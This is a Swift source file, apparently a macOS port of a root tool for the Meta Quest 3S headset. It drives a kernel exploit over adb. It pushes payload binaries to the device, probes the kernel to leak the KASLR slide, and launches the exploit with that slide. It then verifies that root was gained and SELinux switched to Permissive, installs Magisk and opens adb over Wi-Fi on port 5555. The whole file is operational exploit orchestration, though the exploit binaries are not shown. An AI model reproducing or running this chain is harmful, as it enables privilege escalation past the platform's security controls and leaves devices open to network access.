import Foundation
import CryptoKit

/// Порт root.ps1 на macOS: та же последовательность проверок, проб и запуск эксплойта через adb.
final class RootRunner {
    private let adbPath: String
    private let mode: String
    private let ip: String
    private let payloadDir: URL
    private let log: (String) -> Void
    private var serial = ""

    init(adbPath: String, mode: String, ip: String, payloadDir: URL, log: @escaping (String) -> Void) {
        self.adbPath = adbPath
        self.mode = mode
        self.ip = ip
        self.payloadDir = payloadDir
        self.log = log
    }

    // MARK: - helpers

    private func step(_ m: String) { log("[*] " + m) }
    private func info(_ m: String) { log("    " + m) }

    private func fail(_ m: String) -> Int32 {
        log("")
        log("[ОШИБКА] " + m)
        return 1
    }

    private func adb(_ args: [String], timeout: Double = 60) -> AdbResult {
        Adb.run(adbPath, args, timeout: timeout)
    }

    @discardableResult
    private func deviceShell(_ command: String, timeout: Double = 60) -> String {
        let cmd = normalize(command)
        return adb(["-s", serial, "shell", cmd], timeout: timeout).output
    }

    private func flat(_ s: String) -> String {
        normalize(s).components(separatedBy: "\n").joined(separator: " | ")
            .trimmingCharacters(in: .whitespacesAndNewlines)
    }

    private func sha256Hex(_ url: URL) -> String? {
        guard let data = try? Data(contentsOf: url) else { return nil }
        return SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
    }

    private func hex(_ v: UInt64) -> String { String(v, radix: 16) }

    // MARK: - основной сценарий

    func run() -> Int32 {
        log("============================================================")
        log("  PryanikQuestROOT - root для Meta Quest 3S (panther)")
        log("  Поддерживается ТОЛЬКО: build \(AppConst.deviceBuild) / kernel \(AppConst.deviceKernel)")
        log("============================================================")
        log("")

        // ------------------------------------------------------------ устройство
        if mode == "usb" {
            step("Ищу шлем по USB (adb devices)...")
            let devOut = adb(["devices"], timeout: 15).output
            var deviceLines: [String] = []
            var netLines: [String] = []
            for l in lines(devOut) {
                if let m = firstMatch("^(\\S+)\\s+device\\s*$", l) {
                    let ser = m[1]
                    if ser.contains(":") || ser.contains("_adb-tls-connect") {
                        netLines.append(ser)
                    } else {
                        deviceLines.append(ser)
                    }
                }
            }
            if deviceLines.isEmpty {
                log(flat(devOut).replacingOccurrences(of: " | ", with: "\n"))
                if !netLines.isEmpty {
                    return fail("Шлем по USB не найден, но есть устройство по сети: \(netLines.joined(separator: ", ")). Выберите в меню пункт 2 (Wi-Fi).")
                }
                return fail("Шлем по USB не найден в состоянии 'device'. Подключите кабель, включите отладку по USB и разрешите отладку на шлеме (окно 'Allow USB debugging').")
            }
            if deviceLines.count > 1 {
                return fail("Найдено несколько USB-устройств: \(deviceLines.joined(separator: ", ")). Оставьте подключённым только шлем.")
            }
            serial = deviceLines[0]
            info("Устройство: \(serial)")
        } else {
            let ipText = ip.trimmingCharacters(in: .whitespacesAndNewlines)
            if ipText.isEmpty { return fail("IP шлема не указан.") }
            var candidates: [String] = []
            if ipText.contains(":") {
                candidates.append(ipText)
            } else {
                let mdns = adb(["mdns", "services"], timeout: 15).output
                for m in regexMatches("([0-9]{1,3}(?:\\.[0-9]{1,3}){3}):(\\d+)", mdns) {
                    if m[0].hasPrefix(ipText + ":") { candidates.append(m[0]) }
                }
                candidates.append(ipText + ":5555")
            }
            var connected = ""
            var seen = Set<String>()
            for cand in candidates {
                if seen.contains(cand) { continue }
                seen.insert(cand)
                step("Подключаюсь по Wi-Fi к \(cand)...")
                let conn = adb(["connect", cand], timeout: 20).output
                info(flat(conn))
                let devOut = adb(["devices"], timeout: 15).output
                if hasMatch("(?m)^" + escaped(cand) + "\\s+device\\s*$", normalize(devOut)) {
                    connected = cand
                    break
                }
            }
            if connected.isEmpty {
                return fail("Не удалось подключиться к шлему по IP \(ipText). Включите на шлеме беспроводную отладку (Wireless ADB в разделе Для разработчиков), убедитесь, что шлем в той же Wi-Fi сети, и повторите. Если беспроводная отладка не включена: подключите USB и выполните 'adb tcpip 5555'.")
            }
            serial = connected
            info("Подключено: \(serial)")
        }

        // ------------------------------------------------------------ precheck
        step("Читаю свойства шлема и проверяю версию...")
        let preCmd = #"""
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo DEVICE=$(getprop ro.product.device)
echo KERNEL=$(uname -r)
echo BUILD=$(getprop ro.build.version.incremental)
echo SHELL_ID=$(id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo SU_ID=$(timeout 10 su -c id 2>/dev/null)
echo PREV_BOOT=$(head -n 1 /data/local/tmp/buffter_exploit.log 2>/dev/null)
echo APP_BOOT_MARKER=$(cat /data/local/tmp/buffter_app_boot_marker 2>/dev/null)
echo PROCS_BEGIN
ps -A -o pid,args
echo PROCS_END
"""#
        let pre = deviceShell(preCmd, timeout: 60)
        if pre.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return fail("Не удалось прочитать свойства шлема через ADB.")
        }

        let bootId = marked(pre, "BOOT_ID")
        if !hasMatch("^[0-9a-fA-F-]{8,64}$", bootId) {
            return fail("Не удалось прочитать boot id шлема (значение: '\(bootId)').")
        }

        let device = marked(pre, "DEVICE")
        let kernel = marked(pre, "KERNEL")
        let build = marked(pre, "BUILD")
        info("Модель: \(device) | Ядро: \(kernel) | Сборка: \(build) | Boot: \(bootId)")

        if device != AppConst.deviceName {
            return fail("Root поддерживается ТОЛЬКО для Meta Quest 3S (panther). Это устройство сообщает: '\(device)'. Остановлено.")
        }
        if kernel != AppConst.deviceKernel {
            return fail("Root поддерживается ТОЛЬКО для ядра \(AppConst.deviceKernel). Шлем сообщает: '\(kernel)'. Остановлено.")
        }
        if build != AppConst.deviceBuild {
            return fail("Root поддерживается ТОЛЬКО для сборки \(AppConst.deviceBuild). Шлем сообщает: '\(build)'. Остановлено.")
        }
        info("Версия подходит: Meta Quest 3S, нужные сборка и ядро.")

        let shellIdText = marked(pre, "SHELL_ID")
        let suId = marked(pre, "SU_ID")
        if shellIdText.contains("uid=0") || suId.contains("uid=0") {
            log("")
            log("[=] Root уже активен на этой загрузке.")
            info(suId.isEmpty ? shellIdText : suId)
            enableWifiAdb()
            return 0
        }

        let appMarker = marked(pre, "APP_BOOT_MARKER")
        if appMarker == bootId {
            return fail("На этой загрузке эксплойт уже запускался (boot marker). Перезагрузите шлем и повторите.")
        }
        let prevBoot = marked(pre, "PREV_BOOT")
        if prevBoot.contains("BOOT_ID actual=\(bootId)") {
            return fail("На этой загрузке эксплойт уже запускался (по логу buffter_exploit.log). Перезагрузите шлем и повторите.")
        }

        let enforce = marked(pre, "ENFORCE")
        let enforceRaw = marked(pre, "ENFORCE_RAW")
        if enforce != "Enforcing" || enforceRaw != "1" {
            return fail("SELinux перед запуском: \(enforce) (raw=\(enforceRaw)). Нужно свежее состояние Enforcing — перезагрузите шлем и повторите.")
        }

        if let pm = firstMatch("(?s)PROCS_BEGIN\\r?\\n(.*?)\\r?\\n?PROCS_END", pre) {
            let busy = lines(pm[1]).filter { $0.contains("wq7x_run") || $0.contains("wq7x_kprobe") }
            if !busy.isEmpty {
                return fail("Уже работает другой процесс эксплойта: \(busy.joined(separator: "; ")). Дождитесь окончания или перезагрузите шлем.")
            }
        }

        // ------------------------------------------------------------ payload
        var isDir: ObjCBool = false
        if !FileManager.default.fileExists(atPath: payloadDir.path, isDirectory: &isDir) || !isDir.boolValue {
            return fail("Не найдена папка payload рядом с приложением: \(payloadDir.path)")
        }

        step("Проверяю целостность payload (SHA-256)...")
        for a in AppConst.assetNames {
            let f = payloadDir.appendingPathComponent(a)
            if !FileManager.default.fileExists(atPath: f.path) {
                return fail("В папке payload отсутствует файл: \(a)")
            }
            guard let h = sha256Hex(f) else {
                return fail("Не удалось прочитать файл payload: \(a)")
            }
            if h != AppConst.expectedHashes[a] {
                return fail("Хэш файла payload не совпадает: \(a) (получен \(h))")
            }
        }
        info("Все 13 файлов на месте, хэши совпадают.")

        step("Копирую payload в /data/local/tmp...")
        for a in AppConst.assetNames {
            let local = payloadDir.appendingPathComponent(a)
            let dn = deviceFileName(a)
            let push = adb(["-s", serial, "push", local.path, "/data/local/tmp/" + dn], timeout: 180)
            if push.exit != 0 {
                return fail("adb push не удался для \(a): \(push.output)")
            }
        }

        let stageCmd = #"""
cd /data/local/tmp || exit 1
mkdir -p rb 2>/dev/null
chmod 0777 /data/local/tmp /data/local/tmp/rb 2>/dev/null
chmod 755 wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh asuid submount fixdir rb_daemon rb_su
chmod 644 librootbeer_su.so singularity-Magisk.apk
rm -f buffter_exploit.log buffter_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
: > session.log
: > rootbeer_payload_result
: > rootbeer_result
: > rootbeer_daemon.log
: > rootbeer_guard.log
chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
sha256sum wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh librootbeer_su.so singularity-Magisk.apk asuid submount fixdir rb_daemon rb_su
echo STAGE_DONE
"""#
        let st = deviceShell(stageCmd, timeout: 120)
        if !st.contains("STAGE_DONE") {
            return fail("Не удалось подготовить файлы на шлеме: \(st)")
        }
        var got: [String: String] = [:]
        for ln in lines(st) {
            let t = ln.trimmingCharacters(in: .whitespaces)
            if let mm = firstMatch("^([0-9a-fA-F]{64})\\s+(\\S+)$", t) {
                got[mm[2]] = mm[1].lowercased()
            }
        }
        for a in AppConst.assetNames {
            let dn = deviceFileName(a)
            if got[dn] == nil {
                // Повторная одиночная проверка: общий вывод sha256sum мог потерять строку.
                let one = deviceShell("sha256sum /data/local/tmp/\(dn)", timeout: 30)
                if let mm = firstMatch("^([0-9a-fA-F]{64})\\s+(\\S+)$", one.trimmingCharacters(in: .whitespacesAndNewlines)) {
                    got[dn] = mm[1].lowercased()
                }
            }
            guard let h = got[dn] else {
                return fail("На шлеме не найден файл \(dn)")
            }
            if h != AppConst.expectedHashes[a] {
                return fail("Хэш на шлеме не совпал: \(dn)")
            }
        }
        info("Файлы подготовлены, SHA-256 на шлеме совпадают.")

        var markerCmd = #"""
printf '%s\n' '__BOOTID__' > /data/local/tmp/buffter_app_boot_marker || exit 1
test "$(cat /data/local/tmp/buffter_app_boot_marker)" = '__BOOTID__' || exit 1
echo BOOT_MARKER_SET
"""#
        markerCmd = markerCmd.replacingOccurrences(of: "__BOOTID__", with: bootId)
        let mk = deviceShell(markerCmd, timeout: 30)
        if !mk.contains("BOOT_MARKER_SET") {
            return fail("Не удалось записать boot-marker: \(mk)")
        }

        // ------------------------------------------------------------ KASLR probe
        step("Проба KASLR (wq7x_kprobe)...")
        let probeCmd = #"""
echo PROBE_START=$(date '+%m-%d %H:%M:%S')
cd /data/local/tmp || exit 1
timeout -k 2 30 ./wq7x_kprobe >buffter_kaslr.log 2>&1
echo FILTERPROBE_RC=$?
echo ===KERNEL_TAIL===
logcat -b kernel -d -t 512
"""#
        var probeOut = ""
        var probeRc = ""
        for probeTry in 1...3 {
            probeOut = deviceShell(probeCmd, timeout: 120)
            probeRc = marked(probeOut, "FILTERPROBE_RC")
            if probeRc == "0" { break }
            info("Проба не удалась (код \(probeRc)), повтор \(probeTry) из 3...")
            Thread.sleep(forTimeInterval: 2)
        }
        if probeRc != "0" {
            return fail("wq7x_kprobe завершился с кодом \(probeRc). Перезагрузите шлем и повторите.")
        }
        let probeStart = marked(probeOut, "PROBE_START")
        if probeStart.isEmpty {
            return fail("Не удалось получить время старта пробы. Перезагрузите шлем и повторите.")
        }

        let kernelTail: String
        if let r = probeOut.range(of: "===KERNEL_TAIL===") {
            kernelTail = normalize(String(probeOut[r.upperBound...]))
        } else {
            kernelTail = normalize(probeOut)
        }

        guard let warn = filterWarn(kernelTail) else {
            return fail("Проба не дала свежего WARNING process_preds+0x6c8 с Comm: wq7x_kprobe. Перезагрузите шлем и повторите.")
        }
        if warn.stamp < probeStart {
            return fail("Найден устаревший WARN (\(warn.stamp)), новее старта пробы (\(probeStart)) нет. Перезагрузите шлем и повторите.")
        }
        let slideResult = computeSlide(x28: warn.x28)
        if let err = slideResult.error { return fail(err) }
        let slideHex = slideResult.hex
        info("WARN \(warn.stamp), x28=\(hex(warn.x28)), slide=\(slideHex)")

        // ------------------------------------------------------------ exploit
        step("Запускаю эксплойт (одна попытка на эту загрузку)...")
        var exploitCmd = #"""
cd /data/local/tmp || exit 1
rm -f buffter_exploit.log
setsid sh -c './wq7x_run 16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5 __SLIDE__ >buffter_exploit.log 2>&1; echo EXPLOIT_RC=$? >>buffter_exploit.log' >/dev/null 2>&1 </dev/null &
echo EXPLOIT_STARTED=$!
"""#
        exploitCmd = exploitCmd.replacingOccurrences(of: "__SLIDE__", with: slideHex)
        let startOut = deviceShell(exploitCmd, timeout: 30)
        if !startOut.contains("EXPLOIT_STARTED=") {
            return fail("Не удалось запустить эксплойт: \(startOut)")
        }

        info("Эксплойт запущен. Ждём завершения (до 15 минут, не отключайте шлем)...")
        let deadline = Date().addingTimeInterval(900)
        var exploitLog = ""
        var finished = false
        while Date() < deadline {
            Thread.sleep(forTimeInterval: 2)
            exploitLog = normalize(deviceShell("cat /data/local/tmp/buffter_exploit.log 2>/dev/null", timeout: 20))
            if exploitLog.contains("BUFFTER_PAYLOAD_DONE") || exploitLog.contains("EXPLOIT_RC=") {
                finished = true
                break
            }
        }
        if !finished {
            return fail("Эксплойт не завершился за 15 минут. Последние строки лога:\n" + tailText(exploitLog, 12) + "\nПерезагрузите шлем и повторите.")
        }
        if !exploitLog.contains("BUFFTER_PAYLOAD_DONE rc=0") {
            return fail("Эксплойт завершился без успешного маркера BUFFTER_PAYLOAD_DONE rc=0. Хвост лога:\n" + tailText(exploitLog, 15) + "\nПерезагрузите шлем и повторите.")
        }
        if !exploitLog.contains("SESSION_RC=0") {
            return fail("В логе эксплойта нет SESSION_RC=0. Перезагрузите шлем и повторите.")
        }
        if !exploitLog.contains("STAGE1_LEAK") || !exploitLog.contains("STAGE2_FINAL_ARMED") {
            return fail("В логе эксплойта нет маркеров STAGE1_LEAK / STAGE2_FINAL_ARMED. Перезагрузите шлем и повторите.")
        }
        let slideRegex = "(?m)^KASLR slide=(?:0x)?" + escaped(slideHex) + "(\\s|$)"
        if !hasMatch(slideRegex, exploitLog) {
            return fail("Эксплойт не использовал вычисленный slide \(slideHex). Перезагрузите шлем и повторите.")
        }
        if !hasMatch("CapEff:\\s*000001ffffffffff", exploitLog) {
            return fail("Лог эксплойта не показывает полный набор capabilities (CapEff=000001ffffffffff).")
        }
        if !hasMatch("(?m)^BRIDGE_ENFORCE_RAW=0\\s*$", exploitLog) {
            return fail("Лог эксплойта не показывает SELinux enforce=0.")
        }
        if !hasMatch("(?m)^BRIDGE_GETENFORCE_AFTER=Permissive\\s*$", exploitLog) {
            return fail("Лог эксплойта не показывает SELinux Permissive после сессии.")
        }

        let proofRe = "^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== buffter payload bridge =====|BUFFTER_PAYLOAD_START|BRIDGE_PID=|uid=0\\(root\\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|BUFFTER_PAYLOAD_DONE|EXPLOIT_RC=)"
        log("    --- ключевые строки лога эксплойта ---")
        for ln in lines(exploitLog) {
            let t = ln.replacingOccurrences(of: "\\s+$", with: "", options: .regularExpression)
            if hasMatch(proofRe, t) {
                info(t)
            }
        }

        // ------------------------------------------------------------ verify
        step("Проверяю root...")
        let verifyCmd = #"""
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo MAGISKD=$(pidof magiskd)
ls -l /system/bin/su /system/bin/magisk 2>/dev/null
cat /data/local/tmp/rootbeer_result 2>/dev/null
"""#
        let ver = deviceShell(verifyCmd, timeout: 30)
        if marked(ver, "BOOT_ID") != bootId {
            return fail("Шлем перезагрузился во время выполнения. Запустите скрипт заново.")
        }
        let vEnforce = marked(ver, "ENFORCE")
        let vEnforceRaw = marked(ver, "ENFORCE_RAW")
        if vEnforce != "Permissive" || vEnforceRaw != "0" {
            return fail("SELinux после эксплойта: \(vEnforce) (raw=\(vEnforceRaw)), ожидалось Permissive/0.")
        }
        if !ver.contains("ROOTBEER_RESULT=1") {
            return fail("В /data/local/tmp/rootbeer_result нет ROOTBEER_RESULT=1.")
        }
        let magiskd = marked(ver, "MAGISKD")
        if magiskd.isEmpty {
            return fail("Процесс magiskd не запущен.")
        }
        let suOut = deviceShell("su -c id", timeout: 30)
        if !suOut.contains("uid=0") {
            return fail("su -c id не вернул uid=0: \(suOut)")
        }
        let grantOut = deviceShell("pm grant com.pryanik.questroot android.permission.WRITE_SECURE_SETTINGS", timeout: 30).trimmingCharacters(in: .whitespacesAndNewlines)
        if grantOut.isEmpty {
            info("Право WRITE_SECURE_SETTINGS выдано приложению PryanikQuestROOT (если оно установлено).")
        } else {
            info("pm grant: \(grantOut)")
        }

        log("")
        log("============================================================")
        log("  ROOT ПОЛУЧЕН!")
        log("============================================================")
        info(suOut.trimmingCharacters(in: .whitespacesAndNewlines))
        info("magiskd pid: \(magiskd), SELinux: \(vEnforce)")
        log("")
        log("Root рантаймовый: разделы не изменяются, после перезагрузки шлема root пропадёт.")
        log("На этой загрузке повторный запуск невозможен (одна попытка на boot).")
        enableWifiAdb()
        return 0
    }

    // MARK: - ADB по Wi-Fi после USB-рута

    private func enableWifiAdb() {
        if mode != "usb" { return }
        step("Включаю ADB по Wi-Fi...")
        let ipOut = deviceShell("ip -f inet addr show wlan0 2>/dev/null", timeout: 30)
        guard let m = firstMatch("inet\\s+([0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+)", ipOut) else {
            info("Не удалось определить IP шлема (wlan0). Пропускаю включение ADB по Wi-Fi.")
            return
        }
        let wifiIP = m[1]
        let tp = adb(["-s", serial, "tcpip", "5555"], timeout: 30)
        info(flat(tp.output))
        Thread.sleep(forTimeInterval: 2)
        let conn = adb(["connect", wifiIP + ":5555"], timeout: 30)
        info(flat(conn.output))
        let devOut = normalize(adb(["devices"], timeout: 15).output)
        if hasMatch("(?m)^" + escaped(wifiIP + ":5555") + "\\s+device\\s*$", devOut) {
            info("ADB по Wi-Fi включён: \(wifiIP):5555")
            info("Теперь можно без кабеля: adb connect \(wifiIP):5555")
        } else {
            info("ADB по Wi-Fi не подключился автоматически. Вручную: adb connect \(wifiIP):5555")
        }
    }
}
